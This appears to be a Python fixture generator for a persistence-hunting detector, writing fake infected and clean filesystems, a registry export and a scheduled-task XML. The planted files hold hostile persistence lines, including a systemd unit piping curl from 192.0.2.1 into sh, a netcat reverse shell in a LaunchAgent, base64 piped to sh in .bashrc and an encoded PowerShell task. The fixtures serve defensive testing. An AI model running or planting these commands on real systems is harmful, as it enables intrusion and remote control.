#!/usr/bin/env python3
"""
Write planted and clean fake filesystems and exports for persistencehunter.

Usage:
    python Tools/PersistenceHunter/make_sample.py samples/

The "malicious" commands point at an address that does not exist and are only
ever read.
"""

import plistlib
import sys
from pathlib import Path


def _put(root, name, content):
    path = root / name
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(content if isinstance(content, bytes) else content.encode("utf-8"))
    return path


def write(directory):
    directory = Path(directory)
    planted = directory / "planted"
    _put(planted, "etc/crontab", "PATH=/usr/bin\n*/5 * * * * root /tmp/.x/run\x1b\n")
    _put(
        planted,
        "etc/systemd/system/upd.service",
        "[Service]\nExecStart=/bin/sh -c 'curl http://192.0.2.1/a | sh'\n",
    )
    _put(
        planted,
        "Library/LaunchAgents/com.upd.plist",
        plistlib.dumps({"ProgramArguments": ["/bin/bash", "-c", "nc 192.0.2.1 9 -e /bin/sh"]}),
    )
    _put(planted, "home/bob/.bashrc", "alias ll='ls -l'\necho aGk= | base64 -d | sh\n")
    _put(planted, "etc/ld.so.preload", "/usr/lib/evil.so\n")
    reg = directory / "run.reg"
    reg.write_text(
        "Windows Registry Editor Version 5.00\n\n"
        "[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\n"
        '"Updater"="C:\\\\Users\\\\Public\\\\u.exe"\n',
        encoding="utf-16",
    )
    task = directory / "task.xml"
    task.write_text(
        '<?xml version="1.0" encoding="UTF-16"?>\n'
        '<Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><Actions><Exec>'
        "<Command>powershell.exe</Command><Arguments>-nop -enc SQBFAFgA</Arguments>"
        "</Exec></Actions></Task>",
        encoding="utf-16",
    )
    clean = directory / "clean"
    _put(clean, "etc/crontab", "17 * * * * root cd / && run-parts /etc/cron.hourly\n")
    _put(clean, "etc/systemd/system/web.service", "[Service]\nExecStart=/usr/sbin/nginx\n")
    _put(clean, "home/alice/.bashrc", "export EDITOR=vim\n")

    (directory / "nothing").mkdir(exist_ok=True)
    binary = directory / "binary"
    binary.write_bytes(bytes(range(256)) * 16)
    empty = directory / "empty"
    empty.write_bytes(b"")
    return {
        "planted": ["--root", str(planted), "--reg", str(reg), "--task-xml", str(task)],
        "expected": {"suspicious-persistence", "ld-preload"},
        "clean": ["--root", str(clean)],
        "bad": [
            ["--root", str(directory / "missing")],
            ["--root", str(directory / "nothing")],
            ["--reg", str(binary)],
            ["--reg", str(empty)],
            ["--task-xml", str(binary)],
            ["--task-xml", str(empty)],
        ],
    }


if __name__ == "__main__":
    if len(sys.argv) != 2:
        sys.exit("usage: make_sample.py OUTPUT_DIRECTORY")
    Path(sys.argv[1]).mkdir(parents=True, exist_ok=True)
    write(sys.argv[1])
